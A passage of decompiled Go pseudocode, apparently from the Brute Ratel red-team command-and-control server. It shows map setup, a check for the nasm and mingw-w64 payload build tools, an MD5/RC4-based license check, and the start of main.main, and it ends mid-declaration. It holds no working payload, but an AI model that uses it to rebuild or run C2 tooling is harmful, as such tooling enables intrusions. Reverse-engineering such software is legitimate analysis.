                goto LABEL_26;
              for ( k = 0; k < 10; ++k )
              {
                if ( v6[k] != 0 )
                  goto LABEL_26;
              }
              if ( v6[10] == 0xFF && v6[11] == 0xFF )
              {
                v6 += 12;
                v8 -= 12LL;
                v7 = 4;
              }
              else
              {
LABEL_26:
                v6 = nullptr;
                v8 = 0;
                v7 = 0;
              }
            }
            if ( v6 != nullptr )
            {
              v24 = j;
              v26 = result;
              v33.array = v6;
              v33.len = v7;
              v33.cap = v8;
              v30 = net.IP.String(v33);
              str = v30.str;
              len = v30.len;
              v11 = qword_B59A58 + 1;
              v12 = qword_B59A50;
              if ( qword_B59A60 < (unsigned __int64)(qword_B59A58 + 1) )
              {
                v13 = runtime.growslice(1, &RTYPE_string);
                qword_B59A60 = v15;
                if ( dword_B89DB0 != 0 )
                {
                  v16 = runtime.gcWriteBarrier2();
                  *v16 = (void *)v13;
                  v16[1] = (void *)qword_B59A50;
                }
                qword_B59A50 = v13;
                v12 = v13;
                v11 = v14;
                str = v30.str;
                len = v30.len;
              }
              qword_B59A58 = v11;
              v17 = 16 * (v11 - 1);
              *(_QWORD *)(v12 + v17 + 8) = len;
              if ( dword_B89DB0 != 0 )
              {
                v18 = runtime.gcWriteBarrier2();
                *v18 = str;
                v18[1] = *(void **)(v12 + v17);
              }
              *(_QWORD *)(v12 + v17) = str;
              result = v26;
              j = v24;
              v23 = v32._1;
            }
          }
          result += 2;
        }
        result = v27;
        i = v25;
        v22 = v31._1;
      }
      result += 8;
    }
  }
  return result;
}


/* ---- main.make_nec_Maps  @ ./brute_ratel.go:1286  ---- */
// main.make_nec_Maps
RTYPE ***__golang main.make_nec_Maps(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rax
  void **v3; // r11
  __int64 v4; // rax
  void **v5; // r11
  __int64 v6; // rax
  void **v7; // r11
  __int64 v8; // rax
  void **v9; // r11
  __int64 v10; // rax
  void **v11; // r11
  __int64 v12; // rax
  void **v13; // r11
  __int64 v14; // rax
  void **v15; // r11
  __int64 v16; // rax
  void **v17; // r11
  __int64 v18; // rax
  void **v19; // r11
  __int64 v20; // rax
  void **v21; // r11
  __int64 v22; // rax
  void **v23; // r11
  __int64 v24; // rax
  void **v25; // r11
  __int64 v26; // rax
  void **v27; // r11
  __int64 v28; // rax
  void **v29; // r11
  __int64 v30; // rax
  void **v31; // r11
  __int64 v32; // rax
  void **v33; // r11
  __int64 v34; // rax
  void **v35; // r11
  __int64 v36; // rax
  void **v37; // r11
  __int64 v38; // rax
  void **v39; // r11
  __int64 v40; // rax
  void **v41; // r11
  __int64 v42; // rax
  void **v43; // r11
  __int64 v44; // rax
  void **v45; // r11
  __int64 v46; // rax
  void **v47; // r11
  __int64 v48; // rax
  void **v49; // r11
  __int64 v50; // rax
  void **v51; // r11
  __int64 v52; // rax
  void **v53; // r11
  __int64 v54; // rax
  void **v55; // r11
  __int64 v56; // rax
  void **v57; // r11
  __int64 v58; // rax
  void **v59; // r11
  __int64 v60; // rax
  void **v61; // r11
  __int64 v62; // rax
  void **v63; // r11
  __int64 v64; // rax
  void **v65; // r11
  __int64 v66; // rax
  void **v67; // r11
  __int64 v68; // rax
  void **v69; // r11
  __int64 v70; // rax
  void **v71; // r11
  __int64 v72; // rax
  void **v73; // r11
  __int64 v74; // rax
  void **v75; // r11
  __int64 v76; // rax
  void **v77; // r11
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = runtime.makemap_small(a1);
  if ( dword_B89DB0 != 0 )
  {
    v3 = runtime.gcWriteBarrier2();
    *v3 = (void *)v2;
    v3[1] = (void *)qword_B590A0;
  }
  qword_B590A0 = v2;
  v4 = runtime.makemap_small(v2);
  if ( dword_B89DB0 != 0 )
  {
    v5 = runtime.gcWriteBarrier2();
    *v5 = (void *)v4;
    v5[1] = (void *)qword_B590C0;
  }
  qword_B590C0 = v4;
  v6 = runtime.makemap_small(v4);
  if ( dword_B89DB0 != 0 )
  {
    v7 = runtime.gcWriteBarrier2();
    *v7 = (void *)v6;
    v7[1] = (void *)qword_B591B0;
  }
  qword_B591B0 = v6;
  v8 = runtime.makemap_small(v6);
  if ( dword_B89DB0 != 0 )
  {
    v9 = runtime.gcWriteBarrier2();
    *v9 = (void *)v8;
    v9[1] = (void *)qword_B591B8;
  }
  qword_B591B8 = v8;
  v10 = runtime.makemap_small(v8);
  if ( dword_B89DB0 != 0 )
  {
    v11 = runtime.gcWriteBarrier2();
    *v11 = (void *)v10;
    v11[1] = (void *)qword_B590B8;
  }
  qword_B590B8 = v10;
  qword_B898D8 = (__int64)&dword_400000;
  v12 = runtime.makemap_small(v10);
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier2();
    *v13 = (void *)v12;
    v13[1] = (void *)qword_B59010;
  }
  qword_B59010 = v12;
  v14 = runtime.makemap_small(v12);
  if ( dword_B89DB0 != 0 )
  {
    v15 = runtime.gcWriteBarrier2();
    *v15 = (void *)v14;
    v15[1] = (void *)qword_B59018;
  }
  qword_B59018 = v14;
  v16 = runtime.makemap_small(v14);
  if ( dword_B89DB0 != 0 )
  {
    v17 = runtime.gcWriteBarrier2();
    *v17 = (void *)v16;
    v17[1] = (void *)qword_B59100;
  }
  qword_B59100 = v16;
  v18 = runtime.makemap_small(v16);
  if ( dword_B89DB0 != 0 )
  {
    v19 = runtime.gcWriteBarrier2();
    *v19 = (void *)v18;
    v19[1] = (void *)qword_B590B0;
  }
  qword_B590B0 = v18;
  v20 = runtime.makemap_small(v18);
  if ( dword_B89DB0 != 0 )
  {
    v21 = runtime.gcWriteBarrier2();
    *v21 = (void *)v20;
    v21[1] = (void *)qword_B590C8;
  }
  qword_B590C8 = v20;
  v22 = runtime.makemap_small(v20);
  if ( dword_B89DB0 != 0 )
  {
    v23 = runtime.gcWriteBarrier2();
    *v23 = (void *)v22;
    v23[1] = (void *)qword_B590D0;
  }
  qword_B590D0 = v22;
  v24 = runtime.makemap_small(v22);
  if ( dword_B89DB0 != 0 )
  {
    v25 = runtime.gcWriteBarrier2();
    *v25 = (void *)v24;
    v25[1] = (void *)qword_B590D8;
  }
  qword_B590D8 = v24;
  v26 = runtime.makemap_small(v24);
  if ( dword_B89DB0 != 0 )
  {
    v27 = runtime.gcWriteBarrier2();
    *v27 = (void *)v26;
    v27[1] = (void *)qword_B590A8;
  }
  qword_B590A8 = v26;
  v28 = runtime.makemap_small(v26);
  if ( dword_B89DB0 != 0 )
  {
    v29 = runtime.gcWriteBarrier2();
    *v29 = (void *)v28;
    v29[1] = (void *)qword_B59098;
  }
  qword_B59098 = v28;
  v30 = runtime.makemap_small(v28);
  if ( dword_B89DB0 != 0 )
  {
    v31 = runtime.gcWriteBarrier2();
    *v31 = (void *)v30;
    v31[1] = (void *)qword_B591C0;
  }
  qword_B591C0 = v30;
  v32 = runtime.makemap_small(v30);
  if ( dword_B89DB0 != 0 )
  {
    v33 = runtime.gcWriteBarrier2();
    *v33 = (void *)v32;
    v33[1] = (void *)qword_B591C8;
  }
  qword_B591C8 = v32;
  v34 = runtime.makemap_small(v32);
  if ( dword_B89DB0 != 0 )
  {
    v35 = runtime.gcWriteBarrier2();
    *v35 = (void *)v34;
    v35[1] = (void *)qword_B59108;
  }
  qword_B59108 = v34;
  v36 = runtime.makemap_small(v34);
  if ( dword_B89DB0 != 0 )
  {
    v37 = runtime.gcWriteBarrier2();
    *v37 = (void *)v36;
    v37[1] = (void *)qword_B590F0;
  }
  qword_B590F0 = v36;
  v38 = runtime.makemap_small(v36);
  if ( dword_B89DB0 != 0 )
  {
    v39 = runtime.gcWriteBarrier2();
    *v39 = (void *)v38;
    v39[1] = (void *)qword_B59080;
  }
  qword_B59080 = v38;
  v40 = runtime.makemap_small(v38);
  if ( dword_B89DB0 != 0 )
  {
    v41 = runtime.gcWriteBarrier2();
    *v41 = (void *)v40;
    v41[1] = (void *)qword_B59000;
  }
  qword_B59000 = v40;
  v42 = runtime.makemap_small(v40);
  if ( dword_B89DB0 != 0 )
  {
    v43 = runtime.gcWriteBarrier2();
    *v43 = (void *)v42;
    v43[1] = (void *)qword_B59180;
  }
  qword_B59180 = v42;
  v44 = runtime.makemap_small(v42);
  if ( dword_B89DB0 != 0 )
  {
    v45 = runtime.gcWriteBarrier2();
    *v45 = (void *)v44;
    v45[1] = (void *)qword_B590F8;
  }
  qword_B590F8 = v44;
  v46 = runtime.makemap_small(v44);
  if ( dword_B89DB0 != 0 )
  {
    v47 = runtime.gcWriteBarrier2();
    *v47 = (void *)v46;
    v47[1] = (void *)qword_B59188;
  }
  qword_B59188 = v46;
  v48 = runtime.makemap_small(v46);
  if ( dword_B89DB0 != 0 )
  {
    v49 = runtime.gcWriteBarrier2();
    *v49 = (void *)v48;
    v49[1] = (void *)qword_B59190;
  }
  qword_B59190 = v48;
  v50 = runtime.makemap_small(v48);
  if ( dword_B89DB0 != 0 )
  {
    v51 = runtime.gcWriteBarrier2();
    *v51 = (void *)v50;
    v51[1] = (void *)qword_B591A0;
  }
  qword_B591A0 = v50;
  v52 = runtime.makemap_small(v50);
  if ( dword_B89DB0 != 0 )
  {
    v53 = runtime.gcWriteBarrier2();
    *v53 = (void *)v52;
    v53[1] = (void *)qword_B59198;
  }
  qword_B59198 = v52;
  v54 = runtime.makemap_small(v52);
  if ( dword_B89DB0 != 0 )
  {
    v55 = runtime.gcWriteBarrier2();
    *v55 = (void *)v54;
    v55[1] = (void *)qword_B591A8;
  }
  qword_B591A8 = v54;
  v56 = runtime.makemap_small(v54);
  if ( dword_B89DB0 != 0 )
  {
    v57 = runtime.gcWriteBarrier2();
    *v57 = (void *)v56;
    v57[1] = (void *)qword_B59088;
  }
  qword_B59088 = v56;
  v58 = runtime.makemap_small(v56);
  if ( dword_B89DB0 != 0 )
  {
    v59 = runtime.gcWriteBarrier2();
    *v59 = (void *)v58;
    v59[1] = (void *)qword_B59090;
  }
  qword_B59090 = v58;
  v60 = runtime.makemap_small(v58);
  if ( dword_B89DB0 != 0 )
  {
    v61 = runtime.gcWriteBarrier2();
    *v61 = (void *)v60;
    v61[1] = (void *)qword_B59078;
  }
  qword_B59078 = v60;
  v62 = runtime.makemap_small(v60);
  if ( dword_B89DB0 != 0 )
  {
    v63 = runtime.gcWriteBarrier2();
    *v63 = (void *)v62;
    v63[1] = (void *)qword_B590E0;
  }
  qword_B590E0 = v62;
  v64 = runtime.makemap_small(v62);
  if ( dword_B89DB0 != 0 )
  {
    v65 = runtime.gcWriteBarrier2();
    *v65 = (void *)v64;
    v65[1] = (void *)qword_B590E8;
  }
  qword_B590E8 = v64;
  byte_B89829 = 0;
  v66 = runtime.makemap_small(v64);
  if ( dword_B89DB0 != 0 )
  {
    v67 = runtime.gcWriteBarrier2();
    *v67 = (void *)v66;
    v67[1] = (void *)qword_B59110;
  }
  qword_B59110 = v66;
  v68 = runtime.makemap_small(v66);
  if ( dword_B89DB0 != 0 )
  {
    v69 = runtime.gcWriteBarrier2();
    *v69 = (void *)v68;
    v69[1] = (void *)qword_B59118;
  }
  qword_B59118 = v68;
  v70 = runtime.makemap_small(v68);
  if ( dword_B89DB0 != 0 )
  {
    v71 = runtime.gcWriteBarrier2();
    *v71 = (void *)v70;
    v71[1] = (void *)qword_B59120;
  }
  qword_B59120 = v70;
  v72 = runtime.makemap_small(v70);
  if ( dword_B89DB0 != 0 )
  {
    v73 = runtime.gcWriteBarrier2();
    *v73 = (void *)v72;
    v73[1] = (void *)qword_B59128;
  }
  qword_B59128 = v72;
  v74 = runtime.makemap_small(v72);
  if ( dword_B89DB0 != 0 )
  {
    v75 = runtime.gcWriteBarrier2();
    *v75 = (void *)v74;
    v75[1] = (void *)qword_B59130;
  }
  qword_B59130 = v74;
  v76 = runtime.makemap_small(v74);
  if ( dword_B89DB0 != 0 )
  {
    v77 = runtime.gcWriteBarrier2();
    *v77 = (void *)v76;
    v77[1] = (void *)qword_B59138;
  }
  qword_B59138 = v76;
  return main.get_local_ips(v76);
}


/* ---- main.check_deps  @ ./brute_ratel.go:1347  ---- */
// main.check_deps
__int64 __golang main.check_deps(__int64 a1)
{
  __int64 v1; // r14
  __int64 result; // rax
  `os/exec.Cmd` *v3; // rax
  __int64 v4; // rax
  __int64 v5; // rax
  char v6; // cl
  char v7; // al
  __int64 v8; // rcx
  __int64 v9; // rax
  __int64 v10; // rax
  __int64 v11; // rbx
  __int64 v12; // [rsp+8h] [rbp-A0h]
  __int64 v13; // [rsp+18h] [rbp-90h]
  __int128 v14; // [rsp+30h] [rbp-78h] BYREF
  _QWORD v15[2]; // [rsp+40h] [rbp-68h] BYREF
  __int128 v16; // [rsp+50h] [rbp-58h] BYREF
  __int128 v17; // [rsp+60h] [rbp-48h]
  char *v18; // [rsp+70h] [rbp-38h]
  _QWORD v19[6]; // [rsp+78h] [rbp-30h]
  _2__QWORDs v20; // 0:kr00_16.16
  _2__QWORDs v21; // 0:kr10_16.16
  _2__QWORDs v22; // 0:kr50_16.16
  `_[]uint8_error` v23; // 0:kr20_40.40

  while ( (unsigned __int64)&v16 + 8 <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v18 = "nasm";
  v19[0] = 4;
  v19[1] = "x86_64-w64-mingw32-ld";
  v19[2] = 21;
  v19[3] = "x86_64-w64-mingw32-gcc";
  v19[4] = 22;
  for ( result = 0; result < 3; result = v12 + 1 )
  {
    v12 = result;
    v15[0] = &unk_84C025;
    v15[1] = 2;
    v13 = 2 * result;
    v3 = (`os/exec.Cmd` *)`os/exec.Command`(v19[2 * result - 1], v19[2 * result], v15, 1, 1);
    v23 = `os/exec.(*Cmd).Output`(v3);
    if ( v23._1.tab != nullptr )
    {
      v22 = ((_2__QWORDs (__golang *)(void *, signed __int64))*((_QWORD *)v23._1.tab + 3))(v23._1.data, v23._0.len);
      v16 = 0;
      v17 = 0;
      v4 = runtime.convTstring(v19[v13 - 1], v19[v13]);
      *(_QWORD *)&v16 = &RTYPE_string;
      *((_QWORD *)&v16 + 1) = v4;
      v5 = runtime.convTstring(v22._0, v22._1);
      *(_QWORD *)&v17 = &RTYPE_string;
      *((_QWORD *)&v17 + 1) = v5;
      log.Fatalf(
        "Error - Do you have (%s) installed? : %s\nPlease use the 'install.sh' script to install nasm and mingw-w64.",
        106,
        &v16,
        2,
        2);
    }
    else
    {
      v20 = runtime.slicebytetostring(0, v23._0.array, v23._0.len);
      v10 = v20._0;
      v11 = v20._1;
      if ( v20._1 != 0 )
      {
        v7 = runtime.memequal(v20._1 + v20._0 - 1LL, unk_90EFF0, 1);
        v11 = v20._1;
        v6 = v7;
        v10 = v20._0;
      }
      else
      {
        v6 = 0;
      }
      if ( v6 != 0 )
      {
        v8 = v11 - 1;
        if ( v11 == 0 )
          runtime.panicSliceAlen(v10, 0, v8);
      }
      else
      {
        v8 = v11;
      }
      if ( v8 != 0 )
      {
        v14 = 0;
        v9 = runtime.convTstring(v10, v8);
        *(_QWORD *)&v14 = &RTYPE_string;
        *((_QWORD *)&v14 + 1) = v9;
        v21 = fmt.Sprintf("Using %s", 8, &v14, 1, 1);
        main.verbosity_logger(v21._0, v21._1);
      }
    }
  }
  return result;
}


/* ---- main.printDefaultHelp  @ ./brute_ratel.go:1362  ---- */
// main.printDefaultHelp
__int64 __golang main.printDefaultHelp(__int64 a1)
{
  __int64 v1; // r14
  _QWORD v3[5]; // [rsp+0h] [rbp-28h] BYREF
  _UNKNOWN *retaddr; // [rsp+28h] [rbp+0h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v3[0] = &RTYPE_string;
  v3[1] = &sRatel;
  v3[2] = &RTYPE_string;
  v3[3] = &sRunRatelServer;
  fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v3, 2, 2);
  return fmt.Fprintf(`go.itab.*os.File,*io.Writer`, qword_B59350, unk_90EFF0, 1, 0, 0, 0);
}


/* ---- main.getUidSum  @ ./brute_ratel.go:1367  ---- */
// main.getUidSum
_QWORD_x2 __golang main.getUidSum(__int64 a1, int a2, int a3, int a4, int a5, int a6, int a7, int a8, int a9)
{
  __int64 v9; // r14
  __int64 v10; // rbx
  __int64 v11; // rsi
  __int64 v12; // rdx
  __int64 v13; // rsi
  __int64 v14; // rcx
  __int64 v15; // rdi
  __int64 v16; // rax
  __int64 v17; // rbx
  __int64 v18; // rcx
  __int64 v19; // rdi
  __int64 v20; // rax
  __int64 v21; // rbx
  __int64 v22; // rcx
  __int64 v23; // rdi
  __int64 v24; // rsi
  __int64 v25; // rax
  __int64 v26; // rbx
  __int64 v27; // [rsp+20h] [rbp-F0h]
  __int64 v28; // [rsp+50h] [rbp-C0h]
  __int64 v29; // [rsp+58h] [rbp-B8h]
  __int64 v30; // [rsp+60h] [rbp-B0h]
  _BYTE v31[32]; // [rsp+80h] [rbp-90h] BYREF
  __int64 v32; // [rsp+A0h] [rbp-70h]
  __int64 v33; // [rsp+A8h] [rbp-68h]
  __int64 v34; // [rsp+B0h] [rbp-60h]
  __int64 v35; // [rsp+B8h] [rbp-58h]
  __int64 v36; // [rsp+C0h] [rbp-50h]
  _QWORD v37[2]; // [rsp+C8h] [rbp-48h] BYREF
  _QWORD v38[2]; // [rsp+D8h] [rbp-38h] BYREF
  _QWORD v39[2]; // [rsp+E8h] [rbp-28h] BYREF
  _QWORD v40[3]; // [rsp+F8h] [rbp-18h] BYREF
  _3__QWORDs v42; // 0:kr48_24.24
  _3__QWORDs v43; // 0:kr60_24.24
  _4__QWORDs v44; // 0:kr00_32.32
  _5__QWORDs File; // 0:kr20_40.40

  while ( (unsigned __int64)v31 <= *(_QWORD *)(v9 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  syscall.rawSyscallNoError(a1, a2, a3, a4, a5, a6, a7, a8, a9, 102, 0, 0, 0);
  if ( v27 != 0 )
  {
    v40[0] = &RTYPE_string;
    v40[1] = &sPermissionDeni_1;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v40, 1, 1);
    os.Exit(0);
  }
  v35 = main.rc4EncryptEncodeToString(
          (uint8 *)off_B4FB30,
          qword_B4FB38,
          qword_B4FB40,
          (__int64)off_B4FB50,
          qword_B4FB58,
          qword_B4FB60,
          0);
  v30 = v10;
  v44 = os.Stat(v35, v10);
  v18 = v44._2;
  v19 = v44._3;
  if ( v44._2 != 0 )
  {
    v39[0] = &RTYPE_string;
    v39[1] = &sUnsupportedOpe_0;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v39, 1, 1);
    os.Exit(0);
  }
  File = os.ReadFile(v35, v30, v18, v19, v11);
  v20 = File._0;
  v21 = File._1;
  v22 = File._2;
  v23 = File._3;
  v24 = File._4;
  v32 = File._0;
  if ( File._3 != 0 )
  {
    v38[0] = &RTYPE_string;
    v38[1] = &sPermissionDeni_0;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v38, 1, 1);
    v20 = os.Exit(0);
  }
  v43 = os.hostname(v20, v21, v22, v23, v24);
  if ( v43._2 != 0 )
  {
    v33 = v43._0;
    v37[0] = &RTYPE_string;
    v37[1] = &sPermissionDeni_0;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v37, 1, 1);
    os.Exit(0);
  }
  v42 = runtime.stringtoslicebyte(v31);
  v25 = v42._0;
  v26 = v42._1;
  v12 = File._1;
  v13 = File._1 + v42._1;
  v14 = File._2;
  if ( File._2 < File._1 + v42._1 )
  {
    v36 = v42._0;
    v16 = runtime.growslice(v42._1, &RTYPE_uint8);
    v12 = File._1;
    v15 = v16;
    v13 = v17;
    v25 = v36;
    v26 = v42._1;
  }
  else
  {
    v15 = v32;
  }
  v34 = v15;
  v29 = v14;
  v28 = v13;
  runtime.memmove(v15 + v12, v25, v26);
  return `crypto/md5.Sum`(v34, v28, v29);
}


/* ---- main.throwPackageError  @ ./brute_ratel.go:1394  ---- */
// main.throwPackageError
__int64 __golang main.throwPackageError(__int64 a1)
{
  __int64 v1; // r14
  _QWORD v3[3]; // [rsp+0h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+18h] [rbp+0h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v3[0] = &RTYPE_string;
  v3[1] = &off_911E90;
  fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v3, 1, 1);
  return os.Exit(0);
}


/* ---- main.main  @ ./brute_ratel.go:1399  ---- */
// main.main
void main.main()
{
  __int64 v0; // rax
  int v1; // ecx
  int v2; // ebx
  int v3; // edi
  int v4; // esi
  int v5; // r8d
  int v6; // r9d
  int v7; // r10d
  int v8; // r11d
  __int64 v9; // r14
  __int64 v10; // rsi
  __int64 v11; // rax
  __int64 v12; // rax
  __int64 v13; // rbx
  __int64 v14; // rax
  __int64 v15; // rax
  __int64 v16; // rbx
  __int64 v17; // rax
  char v18; // cl
  char v19; // al
  __int64 v20; // rcx
  __int64 v21; // rdx
  char v22; // si
  char v23; // al
  __int64 v24; // rsi
  _QWORD *v25; // rax
  __int64 v26; // rcx
  void **v27; // r11
  _QWORD *v28; // rax
  __int64 v29; // rdx
  `map[string]interface {}` *v30; // rbx
  void *v31; // rsi
  void **v32; // r11
  `net/http.Transport` *v33; // rcx
  void **v34; // r11
  `net/http.Transport` *v35; // rcx
  void **v36; // r11
  uint8 *v37; // rdx
  void **v38; // r11
  int v39; // edi
  int v40; // esi
  int v41; // r8d
  int v42; // r9d
  int v43; // r10d
  int v44; // r11d
  __int64 v45; // rax
  __int64 v46; // rbx
  __int64 v47; // rax
  __int64 v48; // rcx
  __int64 v49; // rdx
  int v50; // eax
  int v51; // ecx
  int v52; // ebx
  int v53; // edi
  int v54; // esi
  int v55; // r8d
  int v56; // r9d
  int v57; // r10d
  int v58; // r11d
  __int64 v59; // rbx
  __int64 v60; // rax
  __int64 v61; // rax
  __int64 v62; // rbx
  __int64 v63; // rax
  __int64 v64; // rax
  `map[string]interface {}` *v65; // rsi
  void **v66; // r11
  __int64 v67; // rax
  __int64 v68; // rbx
  __int64 v69; // rax
  _QWORD *v70; // rdx
  __int64 v71; // rcx
  __int64 v72; // rax
  __int64 v73; // rax
  __int64 v74; // rax
  __int64 v75; // rbx
  __int64 v76; // rax
  __int64 v77; // rax
  __int64 v78; // rbx
  __int64 v79; // rax
  __int64 v80; // rdx
  __int64 v81; // rax
  unsigned __int64 v82; // rcx
  unsigned __int64 v83; // rbx
  __int64 v84; // rdx
  __int64 v85; // r9
  bool v86; // cf
  unsigned __int64 v87; // rbx
  unsigned __int64 v88; // rcx
  unsigned __int64 v89; // rsi
  __int64 v90; // r9
  __int64 v91; // rdx
  __int64 v92; // rdi
  __int64 v93; // rcx
  unsigned __int64 v94; // r9
  __int64 v95; // rdi
  __int64 v96; // rdx
  unsigned __int64 v97; // rax
  __int64 v98; // rbx
  __int64 v99; // rax
  __int64 v100; // rbx
  __int64 v101; // rdx
  __int64 v102; // rax
  __int64 v103; // rbx
  unsigned __int64 v104; // rax
  __int64 v105; // rax
  __int64 v106; // rdx
  unsigned __int64 v107; // r10
  __int64 v108; // r11
  __int64 v109; // rcx
  unsigned __int64 v110; // rbx
  unsigned __int8 v111; // di
  char v112; // di
  void **v113; // r11
  __int64 v114; // rax
  __int64 v115; // rax
  __int64 v116; // rax
  signed __int64 v117; // rdx
  __int64 v118; // rax
  __int64 v119; // rbx
  __int64 v120; // rax
  __int64 v121; // rax
  __int64 v122; // rbx
  __int64 v123; // rax
  __int64 v124; // rbx
  __int64 v125; // rax
  __int64 v126; // rbx
  __int64 v127; // rax
  __int64 v128; // rbx
  unsigned __int64 v129; // rax
  __int64 v130; // rbx
  char *v131; // rdx
  void **v132; // r11
  __int64 v133; // rax
  __int64 v134; // rbx
  __int64 v135; // rax
  __int64 v136; // rbx
  __int64 v137; // rax
  __int64 v138; // rbx
  __int64 v139; // rax
  __int64 v140; // rbx
  __int64 v141; // rax
  __int64 v142; // rbx
  __int64 v143; // rax
  __int64 v144; // rbx
  __int64 v145; // rax
  __int64 v146; // rbx
  __int64 v147; // rax
  __int64 v148; // rbx
  __int64 v149; // rax
  __int64 v150; // rbx
  __int64 v151; // rax
  __int64 v152; // rbx
  unsigned __int64 v153; // rax
  __int64 v154; // rbx
  __int64 v155; // rax
  __int64 v156; // rax
  void **v157; // r11
  __int64 v158; // rax
  __int64 v159; // rax
  __int64 v160; // rax
  __int64 v161; // rbx
  __int64 v162; // rax
  __int64 v163; // rax
  void **v164; // r11
  __int64 v165; // rax
  __int64 v166; // rax
  __int64 *v167; // rcx
  void **v168; // r11
  __int64 v169; // rsi
  __int64 v170; // r8
  __int64 v171; // rax
  __int64 nec_Dirs; // rax
  RTYPE ***nec_Maps; // rax
  __int64 v174; // rax
  unsigned __int64 v175; // rbx
  void **v176; // r11
  void **v177; // r11
  __int64 v178; // rax
  void **v179; // r11
  __int64 v180; // rsi
  __int64 v181; // rbx
  __int64 v182; // rax
  int v183; // eax
  int v184; // ecx
  int v185; // ebx
  int v186; // edi
  int v187; // esi
  int v188; // r8d
  int v189; // r9d
  int v190; // r10d
  int v191; // r11d
  __int64 v192; // rax
  __int64 v193; // rax
  `map[string]interface {}` *v194; // rcx
  void **v195; // r11
  __int64 v196; // rax
  __int64 v197; // rcx
  int v198; // edi
  int v199; // esi
  int v200; // r8d
  int v201; // r9d
  int v202; // r10d
  int v203; // r11d
  int v204; // eax
  int v205; // ecx
  int v206; // ebx
  int v207; // edi
  int v208; // esi
  int v209; // r8d
  int v210; // r9d
  int v211; // r10d
  int v212; // r11d
  __int64 v213; // rsi
  __int64 v214; // rax
  __int64 v215; // rax
  __int64 v216; // rbx
  __int64 v217; // rax
  __int64 v218; // rax
  int v219; // eax
  int v220; // ecx
  int v221; // ebx
  int v222; // edi
  int v223; // esi
  int v224; // r8d
  int v225; // r9d
  int v226; // r10d
  int v227; // r11d
  __int64 v228; // rax
  int v229; // eax
  int v230; // ecx
  int v231; // ebx
  int v232; // edi
  int v233; // esi
  int v234; // r8d
  int v235; // r9d
  int v236; // r10d
  int v237; // r11d
  int v238; // eax
  int v239; // ecx
  int v240; // ebx
  int v241; // edi
  int v242; // esi
  int v243; // r8d
  int v244; // r9d
  int v245; // r10d
  int v246; // r11d
  __int64 v247; // rax
  __int64 v248; // rcx
  __int64 v249; // rax
  int v250; // ebx
  int v251; // edi
  int v252; // esi
  int v253; // r8d
  int v254; // r9d
  int v255; // r10d
  void **v256; // r11
  `map[string]interface {}` *v257; // rcx
  __int64 v258; // rsi
  __int64 v259; // rax
  __int64 v260; // rax
  __int64 v261; // rbx
  __int64 v262; // rax
  __int64 v263; // rax
  void **v264; // r11
  __int64 v265; // rax
  __int64 v266; // rax
  int v267; // eax
  int v268; // ecx
  int v269; // ebx
  int v270; // edi
  int v271; // esi
  int v272; // r8d
  int v273; // r9d
  int v274; // r10d
  int v275; // r11d
  __int64 v276; // rax
  int v277; // eax
  int v278; // ecx
  int v279; // ebx
  int v280; // edi
  int v281; // esi
  int v282; // r8d
  int v283; // r9d
  int v284; // r10d
  int v285; // r11d
  __int64 v286; // rcx
  __int64 v287; // rax
  __int64 v288; // rax
  int v289; // ecx
  int v290; // ebx
  int v291; // edi
  int v292; // esi
  int v293; // r8d
  int v294; // r9d
  int v295; // r10d
  int v296; // r11d
  __int64 v297; // rcx
  __int64 v298; // rdi
  __int64 v299; // rax
  unsigned __int64 v300; // rcx
  __int64 v301; // rax
  __int64 v302; // rbx
  __int64 v303; // rax
  __int64 v304; // rbx
  __int64 v305; // rax
  signed __int64 v306; // rax
  signed __int64 v307; // rbx
  __int64 v308; // rcx
  unsigned __int64 v309; // rbx
  __int64 v310; // rax
  __int64 v311; // rbx
  __int64 v312; // rcx
  __int64 v313; // rdi
  __int64 v314; // rax
  __int64 v315; // rbx
  __int64 v316; // rcx
  __int64 v317; // rax
  __int64 v318; // rbx
  __int64 v319; // rcx
  __int64 v320; // rax
  __int64 v321; // rbx
  __int64 v322; // rax
  char v323; // [rsp+6Bh] [rbp-AE5h] BYREF
  char v324; // [rsp+6Ch] [rbp-AE4h] BYREF
  char v325; // [rsp+6Dh] [rbp-AE3h] BYREF
  char v326; // [rsp+6Eh] [rbp-AE2h] BYREF
  char v327; // [rsp+6Fh] [rbp-AE1h] BYREF
  char v328; // [rsp+70h] [rbp-AE0h] BYREF
  char v329; // [rsp+71h] [rbp-ADFh] BYREF
  char v330; // [rsp+72h] [rbp-ADEh] BYREF
  char v331; // [rsp+73h] [rbp-ADDh] BYREF
  char v332; // [rsp+74h] [rbp-ADCh] BYREF
  char v333; // [rsp+75h] [rbp-ADBh] BYREF
  char v334; // [rsp+76h] [rbp-ADAh] BYREF
  char v335; // [rsp+77h] [rbp-AD9h] BYREF
  char v336; // [rsp+78h] [rbp-AD8h] BYREF
  char v337; // [rsp+79h] [rbp-AD7h] BYREF
  char v338; // [rsp+7Ah] [rbp-AD6h] BYREF
  char v339; // [rsp+7Bh] [rbp-AD5h] BYREF
  char v340; // [rsp+7Ch] [rbp-AD4h] BYREF
  char v341; // [rsp+7Dh] [rbp-AD3h] BYREF
  char v342; // [rsp+7Eh] [rbp-AD2h] BYREF
  char v343; // [rsp+7Fh] [rbp-AD1h] BYREF
  __int64 v344; // [rsp+80h] [rbp-AD0h]
  unsigned __int64 v345; // [rsp+88h] [rbp-AC8h]
  __int64 v346; // [rsp+90h] [rbp-AC0h] BYREF
  signed __int64 v347; // [rsp+98h] [rbp-AB8h]
